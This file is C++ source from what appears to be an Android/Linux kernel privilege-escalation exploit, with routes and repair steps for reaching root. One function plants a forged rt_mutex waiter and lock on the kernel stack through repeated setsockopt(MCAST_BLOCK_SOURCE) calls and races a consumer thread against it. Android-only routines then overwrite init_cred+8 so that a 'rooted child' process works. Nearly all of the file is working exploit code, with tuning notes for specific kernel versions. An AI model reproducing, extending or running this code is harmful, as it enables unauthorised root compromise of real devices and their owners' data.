#include <netinet/in.h>
#include <ctime>
#include <unistd.h>

#if defined(__clang__)
#pragma clang diagnostic ignored "-Wvla-cxx-extension"
#endif

#include "common.h"
#include "memory/payload_builder.h"
#include "route/route_status.h"
#include "session/exploit_session.hpp"
#include "session/victim_process.hpp"
#include "kernel/target.h"

using namespace lsprivilege;

namespace lsprivilege::route {
    route::RouteStatus do_kernel5_fake_lock_route(const memory::WriteRequest *request) {
        (void) request;
        route::RouteStatus status = {.code = ROUTE_RETRYABLE};
        profile::MulticastWaiterLayout layout =
                session::g_exploit_session.profile.multicast_layout();
        /* Absent geometry (e.g. an underivable waiter_off) is a hard refusal:
         * one-shot multicast must never guess a landing. */
        if (!layout.buffer_size || !layout.waiter_offset || !layout.task_offset ||
            !layout.lock_offset) {
            status.step = 58;
            status.error_number = EINVAL;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            pr_warning("multicast geometry incomplete (waiter_off not provided)\n");
            return status;
        }
        const size_t stamp_size = *layout.buffer_size;
        /* VLA size comes from the validated profile geometry; the encode step
     * rejects an undersized buffer before any indexed write. */
    __extension__ unsigned char stamp[stamp_size]; // NOLINT(clang-analyzer-core.VLASize)
        memset(stamp, 0, sizeof(stamp));
        if (!memory::encode_multicast_waiter(
            {reinterpret_cast<std::byte *>(stamp), stamp_size},
            static_cast<size_t>(*layout.waiter_offset), *layout.task_offset,
            *layout.lock_offset,
            (session::g_exploit_session.heap.current.fake_task), (session::g_exploit_session.heap.current.fake_lock))) {
            status.step = 59;
            status.error_number = EOVERFLOW;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            pr_warning("multicast byte injection rejected: waiter=%zu task=%zu "
                       "lock=%zu buffer=%zu\n", static_cast<size_t>(*layout.waiter_offset),
                       static_cast<size_t>(*layout.task_offset),
                       static_cast<size_t>(*layout.lock_offset), stamp_size);
            return status;
        }
        /* [probe121] 4.14 waiter_equal safe probe: set ghost waiter->prio = 121
         * (== T's prio after sched_setattr nice=1) so rt_mutex_waiter_equal() hits and
         * rt_mutex_adjust_prio_chain exits at [3] without touching lock/owner. */
        if (session::g_exploit_session.profile.values() != nullptr &&
            session::g_exploit_session.profile.values()->meta.kernel_major == 4) {
            /* [probe120] T is PI-boosted by the owner thread (prio 120) blocked on chain_futex, so
             * after sched_setattr(T, BATCH, nice=1) T->prio stays 120 (rt_effective_prio). */
            constexpr uint32_t kProbeWaiterPrio = 121u;
            constexpr size_t kLegacyWaiterPrioOff = 0x40u;
            const size_t probe_off = static_cast<size_t>(*layout.waiter_offset) + kLegacyWaiterPrioOff;
            if (probe_off + sizeof(kProbeWaiterPrio) <= stamp_size) {
                memcpy(stamp + probe_off, &kProbeWaiterPrio, sizeof(kProbeWaiterPrio));
                pr_info("[probe121] stamp waiter prio=121 @stamp+%zu\n", probe_off);
            }
        }
        uint16_t family = AF_UNSPEC;
        memcpy(stamp + 8, &family, sizeof(family));

        int32_t fd = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
        if (fd < 0) {
            status.step = 60;
            status.error_number = errno;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            return status;
        }
        pr_info("[dbg][route] socket fd=%d; calling setsockopt stamp_size=%zu waiter_off=%zu\n",
                fd, stamp_size, (size_t) *layout.waiter_offset);
        support::log_sync();
        session::g_exploit_session.race.consumer_calls.store(0);
        session::g_exploit_session.race.consumer_success.store(0);
        session::g_exploit_session.race.consumer_stop.store(0);
        session::g_exploit_session.race.route_delay_usec.store(0);
        errno = 0;
        int32_t stamp_result =
                setsockopt(fd, IPPROTO_IP, MCAST_BLOCK_SOURCE, stamp, (socklen_t) sizeof(stamp));
        const int32_t dbg_stamp_errno = errno;
        /* [dbg] Every syscall from this thread reuses its kernel stack and would
         * overwrite the stamped ghost slot, so all debug prints happen BEFORE the
         * consumer is released and the stamp is re-applied with a second
         * setsockopt right after the prints. */
        {
            uint64_t dbg_s0 = 0, dbg_s1 = 0;
            memcpy(&dbg_s0, stamp, sizeof(dbg_s0));
            memcpy(&dbg_s1, stamp + 8, sizeof(dbg_s1));
            pr_info("[dbg][route] setsockopt#1 ret=%d errno=%d stamp[0..15]=%016llx %016llx\n",
                    stamp_result, dbg_stamp_errno, (unsigned long long) dbg_s0, (unsigned long long) dbg_s1);
            support::log_sync();
        }
        status.step = 61;
        status.error_number = dbg_stamp_errno;
        pr_info("[dbg][route] re-stamping with setsockopt#2 before consumer_go=1\n");
        support::log_sync();
        errno = 0;
        int32_t dbg_restamp = setsockopt(fd, IPPROTO_IP, MCAST_BLOCK_SOURCE, stamp, (socklen_t) sizeof(stamp));
        (void) dbg_restamp;
        /* [restamp3] The exit path of a syscall can itself run do_notify_resume()
         * (flood6 console: ghost +8 held do_notify_resume+0x1788, the return slot
         * after bl fpsimd_restore_current_state) when _TIF_FOREIGN_FPSTATE or
         * another work flag is pending on this thread, and that frame overwrites
         * the ghost just stamped.  do_notify_resume() loops until the flags are
         * drained, so stamping once more right after it leaves the ghost intact
         * on the way back to EL0. */
        errno = 0;
        int32_t dbg_restamp2 = setsockopt(fd, IPPROTO_IP, MCAST_BLOCK_SOURCE, stamp, (socklen_t) sizeof(stamp));
        (void) dbg_restamp2; /* silent: no syscall after this until the consumer has run */
        auto &race = session::g_exploit_session.race;
        const int32_t calls_before = race.consumer_calls.load();
        race.consumer_go.store(1);
        bool dbg_saw_inflight = false;
        bool dbg_missed_edge = false;
        for (int32_t spin = 0; spin < 100000000; spin++) {
            if (race.consumer_inflight.load() != 0) {
                dbg_saw_inflight = true;
                break;
            }
            if (race.consumer_calls.load() != calls_before) {
                /* consumer_calls is published only after consumer_inflight=1; re-read
                 * inflight after observing the call counter so a completed call
                 * (inflight back to 0) is distinguished from one not yet started. */
                if (race.consumer_inflight.load() != 0)
                    dbg_saw_inflight = true;
                else
                    dbg_missed_edge = true;
                break;
            }
            __asm__ volatile ("yield" ::: "memory");
        }
        race.consumer_go.store(0);
        /* No syscall (log_sync/pr_info) on this thread while the consumer may still
         * be walking the ghost stamped on this thread's kernel stack. */
        while (dbg_saw_inflight && race.consumer_inflight.load() != 0)
            __asm__ volatile ("yield" ::: "memory");
        if (dbg_saw_inflight || dbg_missed_edge) {
            for (int32_t dbg_grace = 0; dbg_grace < 200000; dbg_grace++)
                __asm__ volatile ("yield" ::: "memory");
        }
        const int32_t dbg_calls = race.consumer_calls.load() - calls_before;
        pr_info("[dbg][route] spin ended; consumer_go=0 stored; calls_delta=%d saw_inflight=%d\n",
                dbg_calls, dbg_saw_inflight ? 1 : 0);
        support::log_sync();
        while (race.consumer_inflight.load() != 0)
            __asm__ volatile ("yield" ::: "memory");
        pr_info("[dbg][route] inflight=0 consumer_calls=%d consumer_success=%d\n",
                session::g_exploit_session.race.consumer_calls.load(),
                session::g_exploit_session.race.consumer_success.load());
        support::log_sync();
        close(fd);
        pr_info("[dbg][route] fd closed\n");
        support::log_sync();
        status.userspace_clean = 1;
        status.kernel_disarmed = 1;
        if (stamp_result == 0 ||
            session::g_exploit_session.race.consumer_success.load() > 0) {
            status.step = 0;
            status.error_number = 0;
            status.code = ROUTE_OK;
        } else {
            status.code = ROUTE_FALLBACK_SAFE;
        }
        pr_info("multicast route status=%d clean=%d/%d step=%d errno=%d\n",
                status.code, status.userspace_clean, status.kernel_disarmed,
                status.step, status.error_number);
        return status;
    }

    /* Acquire every userspace resource owned by the TCP route. No PI consumer or
 * punch operation is armed until this function has completed successfully. */
} // namespace lsprivilege::route

#if defined(__ANDROID__)
#include "race/threads.hpp"
#include "route/route_policy.hpp"

namespace lsprivilege::route {
    /* MulticastPolicy route hooks (Batch 4). Declared in route_policy.hpp,
     * defined here because the implementations are Android-only. The one-shot
     * route keeps its own small stack frame in
     * do_kernel5_fake_lock_route() and shares only the pure payload encoding. */
    bool MulticastPolicy::w2_fast_repair_prebuild(
        session::ExploitSession &exploit_session) noexcept {
        /* 4.14 flood path: every attack_write prepares a fresh one-shot payload
         * page and never stores a reclaim socketpair, so there is no resident
         * page to stash prebuilt. Skip the fast-repair prebuild entirely. */
        if (!exploit_session.heap.current.has_reclaim()) {
            pr_info("W2 fast repair prebuild: no reclaim fd (4.14 one-shot page); skipped\n");
            support::log_sync();
            return true;
        }
        const memory::WriteRequest repair_request = memory::WriteRequest::make(
            exploit_session.addresses.data_alias(
                exploit_session.addresses.init_cred_image_addr()) + 8,
            memory::WriteMode::Zero, 1);
        (exploit_session.heap.current.base) =
                support::prepare_good_kernel_page(repair_request);
        if (!(exploit_session.heap.current.base) || !support::stash_prebuilt_page()) {
            pr_warning("W2 fast repair prebuild failed\n");
            support::discard_prebuilt_page();
            return false;
        }
        pr_info("W2 fast repair payload prebuilt\n");
        return true;
    }

    bool MulticastPolicy::w2_fast_repair_activate(
        session::ExploitSession &exploit_session) noexcept {
        /* 4.14 flood path: there is no resident prebuilt page (one-shot payload
         * pages; reclaim.fd stays -1), but the init_cred+8 repair itself is
         * mandatory: the Credential erase leaves init_cred+8 holding the
         * child-task pointer, and the rooted child only works once that field
         * is zeroed again. Do the same Zero/leaf=1 write with a freshly
         * prepared one-shot page instead of the prebuilt one. */
        if (!exploit_session.heap.prebuilt.has_reclaim()) {
            const memory::WriteRequest repair_request = memory::WriteRequest::make(
                exploit_session.addresses.data_alias(
                    exploit_session.addresses.init_cred_image_addr()) + 8,
                memory::WriteMode::Zero, 1);
            pr_info("W2b: no prebuilt page (one-shot); firing fresh init_cred+8 repair target=0x%zx mode=1 leaf=1\n",
                    repair_request.target);
            support::log_sync();
            (exploit_session.heap.current.base) =
                    support::prepare_good_kernel_page(repair_request);
            if (!(exploit_session.heap.current.base)) {
                pr_warning("W2b fresh repair: prepare failed\n");
                support::log_sync();
                return false;
            }
            const Status repaired = race::run_main_route_threads(repair_request);
            if (!repaired) {
                pr_warning("W2b fresh repair route failed\n");
                support::log_sync();
                return false;
            }
            pr_info("W2b: fresh init_cred+8 repair route done\n");
            support::log_sync();
            session::victim::log_child_proc_state(exploit_session.victim, "after-W2b-repair");
            return true;
        }
        if (!support::activate_prebuilt_page()) {
            pr_warning("W2 fast repair activation failed\n");
            return false;
        }
        const memory::WriteRequest repair_request = memory::WriteRequest::make(
            exploit_session.addresses.data_alias(
                exploit_session.addresses.init_cred_image_addr()) + 8,
            memory::WriteMode::Zero, 1);
        pr_info("W2b: firing prebuilt init_cred+8 repair\n");
        exploit_session.race.fast_repair.store(1);
        const Status repaired = race::run_main_route_threads(repair_request);
        exploit_session.race.fast_repair.store(0);
        if (!repaired) {
            pr_warning("W2 fast repair route failed\n");
            return false;
        }
        return true;
    }
} // namespace lsprivilege::route
#endif
